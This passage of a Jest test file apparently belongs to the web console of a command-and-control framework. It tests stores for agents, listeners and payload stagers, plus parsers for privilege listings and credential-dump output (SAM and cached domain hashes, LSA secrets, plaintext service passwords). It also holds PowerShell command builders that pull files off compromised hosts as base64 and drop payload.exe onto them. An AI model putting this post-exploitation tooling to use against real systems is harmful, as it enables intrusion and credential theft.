    const entries = parseWhoamiPriv(WHOAMI_PRIV);
    expect(entries).toHaveLength(5);
    expect(entries[0]).toMatchObject({ name: "SeDebugPrivilege", description: "Debug programs", state: "Enabled" });
    expect(entries[1]).toMatchObject({ name: "SeChangeNotifyPrivilege", description: "Bypass traverse checking", state: "Enabled" });
    expect(entries[2]).toMatchObject({ name: "SeImpersonatePrivilege" });
    expect(entries[3]).toMatchObject({ name: "SeShutdownPrivilege", state: "Disabled" });
    expect(entries[4]).toMatchObject({ name: "SeUndockPrivilege", state: "Disabled" });
  });

  it("returns empty array for empty input", () => {
    expect(parseWhoamiPriv("")).toEqual([]);
  });

  it("returns empty array for garbage input", () => {
    expect(parseWhoamiPriv("hello world")).toEqual([]);
  });

  it("handles CRLF line endings", () => {
    const crlf = WHOAMI_PRIV.replace(/\n/g, "\r\n");
    const entries = parseWhoamiPriv(crlf);
    expect(entries).toHaveLength(5);
    expect(entries[0].name).toBe("SeDebugPrivilege");
  });

  it("handles output with only one privilege", () => {
    const raw = [
      "Privilege Name                            Description                    State",
      "========================================= ============================== ========",
      "SeChangeNotifyPrivilege                   Bypass traverse checking       Enabled",
    ].join("\n");
    const entries = parseWhoamiPriv(raw);
    expect(entries).toHaveLength(1);
    expect(entries[0]).toMatchObject({ name: "SeChangeNotifyPrivilege", description: "Bypass traverse checking", state: "Enabled" });
  });

  it("skips blank lines in body", () => {
    const raw = [
      "Privilege Name                            Description                    State",
      "========================================= ============================== ========",
      "SeDebugPrivilege                          Debug programs                 Enabled",
      "",
      "SeShutdownPrivilege                       Shut down the system           Disabled",
    ].join("\n");
    const entries = parseWhoamiPriv(raw);
    expect(entries).toHaveLength(2);
  });
});

// ── PrivilegeTabStore ────────────────────────────────────────────

function makePrivilegeResult(agentId: string, label?: string): PrivilegeResult {
  return {
    agentId,
    agentLabel: label ?? `user@${agentId}`,
    entries: [
      { name: "SeDebugPrivilege", description: "Debug programs", state: "Enabled" },
    ],
    raw: "raw whoami /priv output",
    timestamp: new Date().toISOString(),
  };
}

describe("PrivilegeTabStore", () => {
  beforeEach(() => {
    useActionTabStore.setState({ activeTab: "log", processTabs: {}, netstatTabs: {}, serviceTabs: {}, scheduledTaskTabs: {}, privilegeTabs: {} });
  });

  it("addPrivilegeResult creates a tab and switches to it", () => {
    useActionTabStore.getState().addPrivilegeResult(makePrivilegeResult("agent-1"));
    const state = useActionTabStore.getState();
    expect(state.privilegeTabs["agent-1"]).toBeDefined();
    expect(state.activeTab).toBe(privilegeTabId("agent-1"));
  });

  it("addPrivilegeResult for same agent replaces old result", () => {
    const r1 = makePrivilegeResult("agent-1");
    r1.raw = "first";
    useActionTabStore.getState().addPrivilegeResult(r1);

    const r2 = makePrivilegeResult("agent-1");
    r2.raw = "second";
    useActionTabStore.getState().addPrivilegeResult(r2);

    const state = useActionTabStore.getState();
    expect(Object.keys(state.privilegeTabs)).toHaveLength(1);
    expect(state.privilegeTabs["agent-1"].raw).toBe("second");
  });

  it("removePrivilegeTab removes tab and switches to log if active", () => {
    useActionTabStore.getState().addPrivilegeResult(makePrivilegeResult("agent-1"));
    useActionTabStore.getState().removePrivilegeTab("agent-1");
    const state = useActionTabStore.getState();
    expect(state.privilegeTabs["agent-1"]).toBeUndefined();
    expect(state.activeTab).toBe("log");
  });

  it("removePrivilegeTab preserves activeTab if closing a different tab", () => {
    useActionTabStore.getState().addPrivilegeResult(makePrivilegeResult("agent-1"));
    useActionTabStore.getState().addPrivilegeResult(makePrivilegeResult("agent-2"));
    useActionTabStore.getState().removePrivilegeTab("agent-1");
    expect(useActionTabStore.getState().activeTab).toBe(privilegeTabId("agent-2"));
  });
});

// ── parseGetChildItem ────────────────────────────────────────────

const GCI_CSV = [
  '"Mode","Length","LastWriteTime","Name"',
  '"d-----","","2/28/2026 10:00:00 AM","Desktop"',
  '"d-----","","2/27/2026 3:00:00 PM","Documents"',
  '"-a----","46234","2/28/2026 9:00:00 AM","payload.exe"',
  '"-a----","1234","2/27/2026 8:00:00 AM","notes.txt"',
].join("\n");

describe("parseGetChildItem", () => {
  it("parses CSV output with dirs and files", () => {
    const entries = parseGetChildItem(GCI_CSV);
    expect(entries).toHaveLength(4);
    // Dirs first, then files — both alpha sorted
    expect(entries[0]).toMatchObject({ name: "Desktop", isDir: true, size: null });
    expect(entries[1]).toMatchObject({ name: "Documents", isDir: true, size: null });
    expect(entries[2]).toMatchObject({ name: "notes.txt", isDir: false, size: 1234 });
    expect(entries[3]).toMatchObject({ name: "payload.exe", isDir: false, size: 46234 });
  });

  it("sorts directories before files", () => {
    const csv = [
      '"Mode","Length","LastWriteTime","Name"',
      '"-a----","100","1/1/2026","z_file.txt"',
      '"d-----","","1/1/2026","a_dir"',
      '"-a----","200","1/1/2026","a_file.txt"',
      '"d-----","","1/1/2026","z_dir"',
    ].join("\n");
    const entries = parseGetChildItem(csv);
    expect(entries.map((e) => e.name)).toEqual(["a_dir", "z_dir", "a_file.txt", "z_file.txt"]);
  });

  it("handles CRLF line endings", () => {
    const crlf = GCI_CSV.replace(/\n/g, "\r\n");
    const entries = parseGetChildItem(crlf);
    expect(entries).toHaveLength(4);
    expect(entries[0].name).toBe("Desktop");
  });

  it("returns empty array for empty input", () => {
    expect(parseGetChildItem("")).toEqual([]);
  });

  it("returns empty array for garbage input", () => {
    expect(parseGetChildItem("hello world")).toEqual([]);
  });

  it("handles files with no length (empty string)", () => {
    const csv = [
      '"Mode","Length","LastWriteTime","Name"',
      '"-a----","","1/1/2026","empty.log"',
    ].join("\n");
    const entries = parseGetChildItem(csv);
    expect(entries).toHaveLength(1);
    expect(entries[0].size).toBeNull();
  });
});

// ── parseDriveList ──────────────────────────────────────────────

const DRIVES_CSV = [
  '"Name","Used","Free"',
  '"C","53687091200","107374182400"',
  '"D","","214748364800"',
].join("\n");

describe("parseDriveList", () => {
  it("parses drive list CSV output", () => {
    const entries = parseDriveList(DRIVES_CSV);
    expect(entries).toHaveLength(2);
    expect(entries[0]).toMatchObject({ name: "C", used: 53687091200, free: 107374182400 });
    expect(entries[1]).toMatchObject({ name: "D", used: null, free: 214748364800 });
  });

  it("returns empty array for empty input", () => {
    expect(parseDriveList("")).toEqual([]);
  });

  it("returns empty array for garbage input", () => {
    expect(parseDriveList("not csv data")).toEqual([]);
  });

  it("handles CRLF line endings", () => {
    const crlf = DRIVES_CSV.replace(/\n/g, "\r\n");
    const entries = parseDriveList(crlf);
    expect(entries).toHaveLength(2);
  });
});

// ── extractPathFromLsOp ─────────────────────────────────────────

describe("extractPathFromLsOp", () => {
  it("extracts path from Get-ChildItem op", () => {
    expect(extractPathFromLsOp("Get-ChildItem -Path 'C:\\Users' -Force | Select-Object Mode,Length,LastWriteTime,Name | ConvertTo-Csv -NoTypeInformation"))
      .toBe("C:\\Users");
  });

  it("extracts path with spaces", () => {
    expect(extractPathFromLsOp("Get-ChildItem -Path 'C:\\Program Files\\App' -Force | Select-Object Mode,Length,LastWriteTime,Name | ConvertTo-Csv -NoTypeInformation"))
      .toBe("C:\\Program Files\\App");
  });

  it("returns null for non-matching ops", () => {
    expect(extractPathFromLsOp("whoami")).toBeNull();
    expect(extractPathFromLsOp("tasklist /V")).toBeNull();
    expect(extractPathFromLsOp("")).toBeNull();
  });
});

// ── buildLsCommand / buildDrivesCommand / joinWindowsPath ───────

describe("command builders", () => {
  it("buildLsCommand builds correct PowerShell command", () => {
    const cmd = buildLsCommand("C:\\Users");
    expect(cmd).toBe("Get-ChildItem -Path 'C:\\Users' -Force | Select-Object Mode,Length,LastWriteTime,Name | ConvertTo-Csv -NoTypeInformation");
  });

  it("buildDrivesCommand returns correct command", () => {
    expect(buildDrivesCommand()).toBe("Get-PSDrive -PSProvider FileSystem | Select-Object Name,Used,Free | ConvertTo-Csv -NoTypeInformation");
  });

  it("joinWindowsPath joins segments", () => {
    expect(joinWindowsPath("C:\\Users", "admin")).toBe("C:\\Users\\admin");
    expect(joinWindowsPath("C:\\", "Users")).toBe("C:\\Users");
  });
});

// ── Download helpers ────────────────────────────────────────────

describe("buildDownloadCommand", () => {
  it("builds correct PowerShell base64 read command", () => {
    const cmd = buildDownloadCommand("C:\\Users\\admin\\file.txt");
    expect(cmd).toBe("[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\\Users\\admin\\file.txt'))");
  });
});

describe("extractPathFromDownloadOp", () => {
  it("extracts path from download op", () => {
    expect(extractPathFromDownloadOp("[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\\Users\\admin\\file.txt'))"))
      .toBe("C:\\Users\\admin\\file.txt");
  });

  it("extracts path with spaces", () => {
    expect(extractPathFromDownloadOp("[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\\Program Files\\app.exe'))"))
      .toBe("C:\\Program Files\\app.exe");
  });

  it("returns null for non-matching ops", () => {
    expect(extractPathFromDownloadOp("whoami")).toBeNull();
    expect(extractPathFromDownloadOp("Get-ChildItem -Path 'C:\\'")).toBeNull();
    expect(extractPathFromDownloadOp("")).toBeNull();
  });
});

describe("filenameFromPath", () => {
  it("extracts filename from full path", () => {
    expect(filenameFromPath("C:\\Users\\admin\\file.txt")).toBe("file.txt");
  });

  it("returns name when no backslash", () => {
    expect(filenameFromPath("file.txt")).toBe("file.txt");
  });

  it("handles drive root files", () => {
    expect(filenameFromPath("C:\\boot.ini")).toBe("boot.ini");
  });
});

// ── Upload helpers ──────────────────────────────────────────────

describe("buildUploadCommand", () => {
  it("builds correct PowerShell base64 write command", () => {
    const cmd = buildUploadCommand("C:\\Users\\admin\\payload.exe", "AQIDBA==");
    expect(cmd).toBe("[IO.File]::WriteAllBytes('C:\\Users\\admin\\payload.exe', [Convert]::FromBase64String('AQIDBA=='))");
  });
});

describe("extractPathFromUploadOp", () => {
  it("extracts path from upload op", () => {
    expect(extractPathFromUploadOp("[IO.File]::WriteAllBytes('C:\\Users\\admin\\payload.exe', [Convert]::FromBase64String('AQIDBA=='))"))
      .toBe("C:\\Users\\admin\\payload.exe");
  });

  it("extracts path with spaces", () => {
    expect(extractPathFromUploadOp("[IO.File]::WriteAllBytes('C:\\Program Files\\tool.exe', [Convert]::FromBase64String('AA=='))"))
      .toBe("C:\\Program Files\\tool.exe");
  });

  it("returns null for non-matching ops", () => {
    expect(extractPathFromUploadOp("whoami")).toBeNull();
    expect(extractPathFromUploadOp("Get-ChildItem -Path 'C:\\'")).toBeNull();
    expect(extractPathFromUploadOp("")).toBeNull();
  });
});

// ── FileBrowserTabStore ─────────────────────────────────────────

describe("FileBrowserTabStore", () => {
  beforeEach(() => {
    useActionTabStore.setState({ activeTab: "log", processTabs: {}, netstatTabs: {}, serviceTabs: {}, scheduledTaskTabs: {}, fileBrowserTabs: {} });
  });

  it("initFileBrowser creates a tab and switches to it", () => {
    useActionTabStore.getState().initFileBrowser("agent-1", "C:\\Users");
    const state = useActionTabStore.getState();
    expect(state.fileBrowserTabs["agent-1"]).toBeDefined();
    expect(state.fileBrowserTabs["agent-1"].currentPath).toBe("C:\\Users");
    expect(state.fileBrowserTabs["agent-1"].pendingPath).toBe("C:\\Users");
    expect(state.activeTab).toBe(fileBrowserTabId("agent-1"));
  });

  it("updateFileBrowserListing adds to cache and clears pending", () => {
    useActionTabStore.getState().initFileBrowser("agent-1", "C:\\Users");
    const entries = [{ name: "Desktop", isDir: true, size: null, lastModified: "", mode: "d-----" }];
    useActionTabStore.getState().updateFileBrowserListing("agent-1", "C:\\Users", entries);
    const state = useActionTabStore.getState();
    expect(state.fileBrowserTabs["agent-1"].cache["C:\\Users"]).toBeDefined();
    expect(state.fileBrowserTabs["agent-1"].cache["C:\\Users"].entries).toEqual(entries);
    expect(state.fileBrowserTabs["agent-1"].pendingPath).toBeNull();
  });

  it("listing updates accumulate in cache", () => {
    useActionTabStore.getState().initFileBrowser("agent-1", "C:\\");
    const e1 = [{ name: "Users", isDir: true, size: null, lastModified: "", mode: "d-----" }];
    const e2 = [{ name: "admin", isDir: true, size: null, lastModified: "", mode: "d-----" }];
    useActionTabStore.getState().updateFileBrowserListing("agent-1", "C:\\", e1);
    useActionTabStore.getState().updateFileBrowserListing("agent-1", "C:\\Users", e2);
    const state = useActionTabStore.getState();
    expect(Object.keys(state.fileBrowserTabs["agent-1"].cache)).toHaveLength(2);
    expect(state.fileBrowserTabs["agent-1"].cache["C\\"]).toBeUndefined();
    expect(state.fileBrowserTabs["agent-1"].cache["C:\\Users"]).toBeDefined();
  });

  it("updateFileBrowserDrives stores drives and clears pending", () => {
    useActionTabStore.getState().initFileBrowser("agent-1", "C:\\");
    const drives = [{ name: "C", used: 100, free: 200 }];
    useActionTabStore.getState().updateFileBrowserDrives("agent-1", drives);
    const state = useActionTabStore.getState();
    expect(state.fileBrowserTabs["agent-1"].drives).toEqual(drives);
    expect(state.fileBrowserTabs["agent-1"].pendingPath).toBeNull();
  });

  it("setFileBrowserPath changes current path", () => {
    useActionTabStore.getState().initFileBrowser("agent-1", "C:\\Users");
    useActionTabStore.getState().setFileBrowserPath("agent-1", "C:\\Users\\admin");
    expect(useActionTabStore.getState().fileBrowserTabs["agent-1"].currentPath).toBe("C:\\Users\\admin");
  });

  it("setFileBrowserPending sets pending path", () => {
    useActionTabStore.getState().initFileBrowser("agent-1", "C:\\");
    useActionTabStore.getState().setFileBrowserPending("agent-1", "C:\\Users");
    expect(useActionTabStore.getState().fileBrowserTabs["agent-1"].pendingPath).toBe("C:\\Users");
  });

  it("setFileBrowserError sets error and clears pending", () => {
    useActionTabStore.getState().initFileBrowser("agent-1", "C:\\");
    useActionTabStore.getState().setFileBrowserPending("agent-1", "C:\\Secret");
    useActionTabStore.getState().setFileBrowserError("agent-1", "Access denied");
    const state = useActionTabStore.getState();
    expect(state.fileBrowserTabs["agent-1"].error).toBe("Access denied");
    expect(state.fileBrowserTabs["agent-1"].pendingPath).toBeNull();
  });

  it("removeFileBrowserTab removes tab and switches to log if active", () => {
    useActionTabStore.getState().initFileBrowser("agent-1", "C:\\");
    expect(useActionTabStore.getState().activeTab).toBe(fileBrowserTabId("agent-1"));
    useActionTabStore.getState().removeFileBrowserTab("agent-1");
    const state = useActionTabStore.getState();
    expect(state.fileBrowserTabs["agent-1"]).toBeUndefined();
    expect(state.activeTab).toBe("log");
  });

  it("removeFileBrowserTab preserves activeTab if closing a different tab", () => {
    useActionTabStore.getState().initFileBrowser("agent-1", "C:\\");
    useActionTabStore.getState().initFileBrowser("agent-2", "C:\\");
    useActionTabStore.getState().removeFileBrowserTab("agent-1");
    expect(useActionTabStore.getState().activeTab).toBe(fileBrowserTabId("agent-2"));
  });

  it("file browser tabs coexist with other tab types", () => {
    useActionTabStore.getState().addProcessResult(makeResult("agent-1"));
    useActionTabStore.getState().addNetstatResult(makeNetstatResult("agent-1"));
    useActionTabStore.getState().initFileBrowser("agent-1", "C:\\");
    const state = useActionTabStore.getState();
    expect(Object.keys(state.processTabs)).toHaveLength(1);
    expect(Object.keys(state.netstatTabs)).toHaveLength(1);
    expect(Object.keys(state.fileBrowserTabs)).toHaveLength(1);
    expect(state.activeTab).toBe(fileBrowserTabId("agent-1"));
  });

  it("ignores updates for non-existent agent", () => {
    const before = useActionTabStore.getState();
    useActionTabStore.getState().updateFileBrowserListing("ghost", "C:\\", []);
    useActionTabStore.getState().setFileBrowserPath("ghost", "D:\\");
    useActionTabStore.getState().setFileBrowserPending("ghost", "E:\\");
    useActionTabStore.getState().setFileBrowserError("ghost", "fail");
    useActionTabStore.getState().updateFileBrowserDrives("ghost", []);
    const after = useActionTabStore.getState();
    expect(after.fileBrowserTabs).toEqual(before.fileBrowserTabs);
  });
});

// ── PayloadsStore ───────────────────────────────────────────────

describe("PayloadsStore", () => {
  beforeEach(() => {
    usePayloadsStore.setState({
      selectedListenerId: null,
      selectedPayloadType: null,
      payloadTypes: {},
      generatedStager: null,
      loading: false,
    });
  });

  it("setSelectedListenerId updates and clears stager", () => {
    usePayloadsStore.getState().setSelectedListenerId("lsnr-1");
    const state = usePayloadsStore.getState();
    expect(state.selectedListenerId).toBe("lsnr-1");
    expect(state.generatedStager).toBeNull();
  });

  it("setSelectedPayloadType updates and clears stager", () => {
    usePayloadsStore.getState().setSelectedPayloadType("powershell");
    const state = usePayloadsStore.getState();
    expect(state.selectedPayloadType).toBe("powershell");
    expect(state.generatedStager).toBeNull();
  });

  it("setPayloadTypes stores types map", () => {
    const types = { http: [{ name: "powershell", label: "PowerShell", platform: "windows", description: "test" }] };
    usePayloadsStore.getState().setPayloadTypes(types);
    expect(usePayloadsStore.getState().payloadTypes).toEqual(types);
  });

  it("setGeneratedStager stores stager info", () => {
    const stager = { url: "http://test", download_cradle: "IEX..." } as StagerInfo;
    usePayloadsStore.getState().setGeneratedStager(stager);
    expect(usePayloadsStore.getState().generatedStager).toEqual(stager);
  });

  it("setLoading toggles loading state", () => {
    usePayloadsStore.getState().setLoading(true);
    expect(usePayloadsStore.getState().loading).toBe(true);
    usePayloadsStore.getState().setLoading(false);
    expect(usePayloadsStore.getState().loading).toBe(false);
  });
});

// ── NavigationStore ─────────────────────────────────────────────

describe("NavigationStore", () => {
  beforeEach(() => {
    useNavigationStore.setState({ activeMainTab: "agents" });
  });

  it("defaults to agents tab", () => {
    expect(useNavigationStore.getState().activeMainTab).toBe("agents");
  });

  it("setActiveMainTab switches tab", () => {
    useNavigationStore.getState().setActiveMainTab("payloads");
    expect(useNavigationStore.getState().activeMainTab).toBe("payloads");
  });

  it("supports all tab values", () => {
    for (const tab of ["agents", "listeners", "payloads", "chat"] as const) {
      useNavigationStore.getState().setActiveMainTab(tab);
      expect(useNavigationStore.getState().activeMainTab).toBe(tab);
    }
  });
});

// ── ConnectionStore ─────────────────────────────────────────────────

import { useConnectionStore } from "../stores/connection";

describe("ConnectionStore", () => {
  beforeEach(() => {
    localStorage.clear();
    useConnectionStore.setState({
      serverUrl: window.location.origin,
      connected: false,
      error: null,
      token: null,
      username: null,
    });
  });

  it("setAuth stores token and username", () => {
    useConnectionStore.getState().setAuth("tok123", "operator");
    const s = useConnectionStore.getState();
    expect(s.token).toBe("tok123");
    expect(s.username).toBe("operator");
  });

  it("setAuth persists to localStorage", () => {
    useConnectionStore.getState().setAuth("tok123", "operator");
    expect(localStorage.getItem("paradigm_token")).toBe("tok123");
    expect(localStorage.getItem("paradigm_username")).toBe("operator");
  });

  it("clearAuth removes token and username", () => {
    useConnectionStore.getState().setAuth("tok123", "operator");
    useConnectionStore.getState().clearAuth();
    const s = useConnectionStore.getState();
    expect(s.token).toBeNull();
    expect(s.username).toBeNull();
  });

  it("clearAuth removes from localStorage", () => {
    useConnectionStore.getState().setAuth("tok123", "operator");
    useConnectionStore.getState().clearAuth();
    expect(localStorage.getItem("paradigm_token")).toBeNull();
    expect(localStorage.getItem("paradigm_username")).toBeNull();
  });

  it("serverUrl is always window.location.origin", () => {
    expect(useConnectionStore.getState().serverUrl).toBe(window.location.origin);
  });

  it("setConnected clears error", () => {
    useConnectionStore.getState().setError("something broke");
    useConnectionStore.getState().setConnected(true);
    const s = useConnectionStore.getState();
    expect(s.connected).toBe(true);
    expect(s.error).toBeNull();
  });

  it("setError disconnects", () => {
    useConnectionStore.getState().setConnected(true);
    useConnectionStore.getState().setError("lost connection");
    const s = useConnectionStore.getState();
    expect(s.connected).toBe(false);
    expect(s.error).toBe("lost connection");
  });

  it("full login then logout flow", () => {
    // Login
    useConnectionStore.getState().setAuth("secret-token", "paradigm");
    useConnectionStore.getState().setConnected(true);

    let s = useConnectionStore.getState();
    expect(s.serverUrl).toBe(window.location.origin);
    expect(s.token).toBe("secret-token");
    expect(s.username).toBe("paradigm");
    expect(s.connected).toBe(true);

    // Logout
    useConnectionStore.getState().clearAuth();
    useConnectionStore.getState().setConnected(false);

    s = useConnectionStore.getState();
    expect(s.token).toBeNull();
    expect(s.username).toBeNull();
    expect(s.connected).toBe(false);
    expect(localStorage.getItem("paradigm_token")).toBeNull();
    expect(localStorage.getItem("paradigm_username")).toBeNull();
  });
});

// ── parseSecretsDump ────────────────────────────────────────────────

describe("parseSecretsDump", () => {
  it("parses SAM hash lines", () => {
    const raw = "Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\nGuest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n";
    const entries = parseSecretsDump(raw);
    expect(entries).toHaveLength(2);
    expect(entries[0].username).toBe("Administrator");
    expect(entries[0].rid).toBe("500");
    expect(entries[0].lmHash).toBe("aad3b435b51404eeaad3b435b51404ee");
    expect(entries[0].ntHash).toBe("31d6cfe0d16ae931b73c59d7e0c089c0");
    expect(entries[1].username).toBe("Guest");
    expect(entries[1].rid).toBe("501");
  });

  it("returns empty array for empty input", () => {
    expect(parseSecretsDump("")).toHaveLength(0);
  });

  it("handles CRLF line endings", () => {
    const raw = "user1:1001:aad3b435b51404eeaad3b435b51404ee:abcdef0123456789abcdef0123456789:::\r\n";
    const entries = parseSecretsDump(raw);
    expect(entries).toHaveLength(1);
    expect(entries[0].username).toBe("user1");
    expect(entries[0].ntHash).toBe("abcdef0123456789abcdef0123456789");
  });

  it("skips non-hash lines", () => {
    const raw = "[*] Target system bootKey: 0x12345\n[*] Dumping local SAM hashes\nAdministrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n[*] Cleaning up...\n";
    const entries = parseSecretsDump(raw);
    expect(entries).toHaveLength(1);
    expect(entries[0].username).toBe("Administrator");
  });
});

// ── parseDcc2 ───────────────────────────────────────────────────────

describe("parseDcc2", () => {
  it("parses standard DCC2 line", () => {
    const raw = "NORTH.SEVENKINGDOMS.LOCAL/robb.stark:$DCC2$10240#robb.stark#f19bfb9b10ba923f2e28b733e5dd1405\n";
    const entries = parseDcc2(raw);
    expect(entries).toHaveLength(1);
    expect(entries[0].domain).toBe("NORTH.SEVENKINGDOMS.LOCAL");
    expect(entries[0].username).toBe("robb.stark");
    expect(entries[0].hash).toBe("$DCC2$10240#robb.stark#f19bfb9b10ba923f2e28b733e5dd1405");
  });

  it("parses multiple DCC2 entries", () => {
    const raw = [
      "NORTH.SEVENKINGDOMS.LOCAL/robb.stark:$DCC2$10240#robb.stark#f19bfb9b10ba923f2e28b733e5dd1405",
      "NORTH.SEVENKINGDOMS.LOCAL/jon.snow:$DCC2$10240#jon.snow#aabbccdd00112233aabbccdd00112233",
    ].join("\n");
    const entries = parseDcc2(raw);
    expect(entries).toHaveLength(2);
    expect(entries[0].username).toBe("robb.stark");
    expect(entries[1].username).toBe("jon.snow");
  });

  it("returns empty array for empty input", () => {
    expect(parseDcc2("")).toHaveLength(0);
  });

  it("only matches DCC2 lines in mixed output", () => {
    const raw = [
      "[*] Target system bootKey: 0x12345",
      "[*] Dumping local SAM hashes",
      "Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::",
      "[*] Dumping cached domain logon information (domain/username:hash)",
      "NORTH.SEVENKINGDOMS.LOCAL/robb.stark:$DCC2$10240#robb.stark#f19bfb9b10ba923f2e28b733e5dd1405",
      "[*] Cleaning up...",
    ].join("\n");
    const entries = parseDcc2(raw);
    expect(entries).toHaveLength(1);
    expect(entries[0].username).toBe("robb.stark");
  });

  it("handles CRLF line endings", () => {
    const raw = "CORP.LOCAL/admin:$DCC2$10240#admin#aabbccdd00112233aabbccdd00112233\r\n";
    const entries = parseDcc2(raw);
    expect(entries).toHaveLength(1);
    expect(entries[0].domain).toBe("CORP.LOCAL");
    expect(entries[0].username).toBe("admin");
  });

  it("handles DCC2 line with timestamp suffix", () => {
    const raw = "CORP.LOCAL/admin:$DCC2$10240#admin#aabbccdd00112233aabbccdd00112233: (2023-01-15 12:00:00)\n";
    const entries = parseDcc2(raw);
    expect(entries).toHaveLength(1);
    expect(entries[0].hash).toBe("$DCC2$10240#admin#aabbccdd00112233aabbccdd00112233");
  });
});

// ── parseLsaSecrets ─────────────────────────────────────────────────

describe("parseLsaSecrets", () => {
  it("parses DPAPI_SYSTEM keys", () => {
    const raw = [
      "[*] Dumping LSA Secrets",
      "[*] DPAPI_SYSTEM ",
      "dpapi_machinekey:0xf028f27095cf6a21bb3945fb5268ba7791686fc3",
      "dpapi_userkey:0x85c3dc5756aaab878f8a97a3a49c24fe999d1ae1",
      "[*] Cleaning up... ",
    ].join("\n");
    const secrets = parseLsaSecrets(raw);
    expect(secrets).toHaveLength(1);
    expect(secrets[0].type).toBe("dpapi");
    expect(secrets[0].name).toBe("DPAPI_SYSTEM");
    expect(secrets[0].values).toHaveLength(2);
    expect(secrets[0].values[0]).toEqual({ label: "Machine Key", value: "0xf028f27095cf6a21bb3945fb5268ba7791686fc3" });
    expect(secrets[0].values[1]).toEqual({ label: "User Key", value: "0x85c3dc5756aaab878f8a97a3a49c24fe999d1ae1" });
  });

  it("parses NL$KM (skips hex dump, takes summary line)", () => {
    const raw = [
      "[*] Dumping LSA Secrets",
      "[*] NL$KM ",
      " 0000   0F 9B 51 A5 7B FE 5A B3  C7 B5 DD 67 B4 12 45 4B   ..Q.{.Z....g..EK",
      " 0010   D8 99 BE 31 74 06 45 05  8E 4E 89 6A 0F 21 C4 AC   ...1t.E..N.j.!..",
      "NL$KM:0f9b51a57bfe5ab3c7b5dd67b412454bd899be3174064505",
      "[*] Cleaning up... ",
    ].join("\n");
    const secrets = parseLsaSecrets(raw);
    expect(secrets).toHaveLength(1);
    expect(secrets[0].type).toBe("nlkm");
    expect(secrets[0].values[0].value).toBe("0f9b51a57bfe5ab3c7b5dd67b412454bd899be3174064505");
  });

  it("parses $MACHINE.ACC local format", () => {
    const raw = [
      "[*] Dumping LSA Secrets",
      "[*] $MACHINE.ACC ",
      "$MACHINE.ACC: aad3b435b51404eeaad3b435b51404ee:9c6e6e40ea1bef19bcf8a8a21e0cc0f5",
      "$MACHINE.ACC:plain_password_hex:4d0061006300680069006e006500",
      "[*] Cleaning up... ",
    ].join("\n");
    const secrets = parseLsaSecrets(raw);
    expect(secrets).toHaveLength(1);
    expect(secrets[0].type).toBe("machine_account");
    expect(secrets[0].values).toHaveLength(2);
    expect(secrets[0].values[0].label).toBe("NTLM");
    expect(secrets[0].values[0].value).toBe("aad3b435b51404eeaad3b435b51404ee:9c6e6e40ea1bef19bcf8a8a21e0cc0f5");
    expect(secrets[0].values[1].label).toBe("Plain (hex)");
  });

  it("parses $MACHINE.ACC remote format with kerberos keys", () => {
    const raw = [
      "[*] Dumping LSA Secrets",
      "[*] $MACHINE.ACC ",
      "CONTOSO\\DC01$:aad3b435b51404eeaad3b435b51404ee:9c6e6e40ea1bef19bcf8a8a21e0cc0f5:::",
      "CONTOSO\\DC01$:aes256-cts-hmac-sha1-96:abc123def456789012345678901234567890123456789012345678901234",
      "CONTOSO\\DC01$:aes128-cts-hmac-sha1-96:abc123def456789012345678901234567890",
      "CONTOSO\\DC01$:des-cbc-md5:abc123def4567890",
      "CONTOSO\\DC01$:plain_password_hex:4d0061006300680069006e006500",
      "[*] Cleaning up... ",
    ].join("\n");
    const secrets = parseLsaSecrets(raw);
    expect(secrets).toHaveLength(1);
    expect(secrets[0].type).toBe("machine_account");
    expect(secrets[0].values.length).toBeGreaterThanOrEqual(4); // NTLM + 3 kerberos + plain hex
    expect(secrets[0].values[0].label).toBe("NTLM");
  });

  it("parses _SC_ service account", () => {
    const raw = [
      "[*] Dumping LSA Secrets",
      "[*] _SC_WinRM ",
      "CONTOSO\\svc_winrm:P@ssw0rd123!",
      "[*] Cleaning up... ",
    ].join("\n");
    const secrets = parseLsaSecrets(raw);
    expect(secrets).toHaveLength(1);
    expect(secrets[0].type).toBe("service");
    expect(secrets[0].name).toBe("WinRM");
    expect(secrets[0].values).toEqual([
      { label: "Account", value: "CONTOSO\\svc_winrm" },
      { label: "Password", value: "P@ssw0rd123!" },
    ]);
  });

  it("parses DefaultPassword", () => {
    const raw = [
      "[*] Dumping LSA Secrets",
      "[*] DefaultPassword ",
      "WORKGROUP\\Administrator:AutoPass123",
      "[*] Cleaning up... ",
    ].join("\n");
    const secrets = parseLsaSecrets(raw);
    expect(secrets).toHaveLength(1);
    expect(secrets[0].type).toBe("default_password");
    expect(secrets[0].values[0].value).toBe("WORKGROUP\\Administrator");
    expect(secrets[0].values[1].value).toBe("AutoPass123");
  });

  it("returns empty array when no LSA section", () => {
    const raw = "Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n";
    expect(parseLsaSecrets(raw)).toHaveLength(0);
  });

  it("parses full output with multiple secret types", () => {
    const raw = [
      "Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies ",
      "[*] Target system bootKey: 0x0811254c9fb0271a051571075b51d72c",
      "[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)",
      "Administrator:500:aad3b435b51404eeaad3b435b51404ee:20f0c5ae54a24108490278d3899ec802:::",
      "[*] Dumping cached domain logon information (domain/username:hash)",
      "[*] Dumping LSA Secrets",
      "[*] DPAPI_SYSTEM ",
      "dpapi_machinekey:0xf028f27095cf6a21bb3945fb5268ba7791686fc3",
      "dpapi_userkey:0x85c3dc5756aaab878f8a97a3a49c24fe999d1ae1",
      "[*] NL$KM ",
      " 0000   0F 9B 51 A5 7B FE 5A B3  C7 B5 DD 67 B4 12 45 4B   ..Q.{.Z....g..EK",
      "NL$KM:0f9b51a57bfe5ab3c7b5dd67b412454bd899be3174064505",
      "[*] Cleaning up... ",
    ].join("\n");
    const secrets = parseLsaSecrets(raw);
    expect(secrets).toHaveLength(2);
    expect(secrets[0].type).toBe("dpapi");
    expect(secrets[1].type).toBe("nlkm");
  });

  it("handles CRLF line endings", () => {
